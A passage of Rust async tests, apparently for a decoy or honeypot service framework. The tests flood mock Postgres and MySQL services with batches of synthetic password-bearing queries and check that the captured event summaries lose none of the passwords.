        w.write_all(&flood).await.unwrap();
        w
    });
    // One line for each command: none is allowed before a login.
    let mut lines = 0;
    let mut chunk = [0u8; 8192];
    while lines < sent.len() {
        let n = r.read(&mut chunk).await.unwrap();
        assert!(n > 0, "closed after {lines} replies");
        lines += chunk[..n].iter().filter(|&&b| b == b'\n').count();
    }
    drop((r, writer.await.unwrap()));
    let events = farm.wait_summaries(1).await;
    farm.stop().await;
    check_flood(&events, &sent);
}

#[cfg(feature = "svc-postgres")]
#[tokio::test]
async fn postgres_flood_loses_no_password() {
    use crate::svc_postgres_support::{DBADMIN, PG, Variant, configure_pg, pg_surfaces, tls_login};

    let mut farm = Farm::start(FarmOpts {
        configure: Some(Box::new(|c: &mut NodeConfig, dir| {
            configure_pg(c, Variant::A);
            small_queue(c, "postgres", dir);
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, pg_surfaces())]
        })),
        ..FarmOpts::default()
    })
    .await;
    let (mut c, login) = tls_login(farm.addr(DECOY_IP, PG), DBADMIN.0, DBADMIN.1, "appdb").await;
    assert!(login.ok, "{login:?}");
    let mut sent = Vec::new();
    let mut flood = Vec::new();
    for q in 0..40 {
        let calls: Vec<String> = (0..31)
            .map(|i| {
                let password = format!("{FLOOD}{q:02}-{i:02}");
                let call = format!("dblink('host=h password={password}', 's')");
                sent.push(password);
                call
            })
            .collect();
        let sql = format!("SELECT {}", calls.join(", "));
        flood.push(b'Q');
        flood.extend(u32::try_from(sql.len() + 5).unwrap().to_be_bytes());
        flood.extend(sql.as_bytes());
        flood.push(0);
    }
    c.send_raw(&flood).await.unwrap();
    for _ in 0..40 {
        let _ = c.read_results().await;
    }
    c.terminate().await;
    let events = farm.wait_summaries(1).await;
    farm.stop().await;
    check_flood(&events, &sent);
}

#[cfg(feature = "svc-mysql")]
#[tokio::test]
async fn mysql_flood_loses_no_password() {
    use crate::svc_mysql_support::{APPUSER, MY, MyConn, Variant, configure_my, my_surfaces};

    let mut farm = Farm::start(FarmOpts {
        configure: Some(Box::new(|c: &mut NodeConfig, dir| {
            configure_my(c, Variant::A);
            small_queue(c, "mysql", dir);
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, my_surfaces())]
        })),
        ..FarmOpts::default()
    })
    .await;
    let mut c = MyConn::connect(farm.addr(DECOY_IP, MY)).await;
    let login = c.login(APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(login.ok, "{login:?}");
    let mut sent = Vec::new();
    let mut flood = Vec::new();
    for q in 0..40 {
        let users: Vec<String> = (0..31)
            .map(|i| {
                let password = format!("{FLOOD}{q:02}-{i:02}");
                let user = format!("u{i} IDENTIFIED BY '{password}'");
                sent.push(password);
                user
            })
            .collect();
        let sql = format!("CREATE USER {}", users.join(", "));
        // One packet: its length, sequence 0, `COM_QUERY`.
        let len = u32::try_from(sql.len() + 1).unwrap().to_le_bytes();
        flood.extend(&len[..3]);
        flood.extend([0, 0x03]);
        flood.extend(sql.as_bytes());
    }
    c.send_raw(&flood).await.unwrap();
    for _ in 0..40 {
        let _ = c.read_response().await;
    }
    c.quit().await;
    let events = farm.wait_summaries(1).await;
    farm.stop().await;
    check_flood(&events, &sent);
}
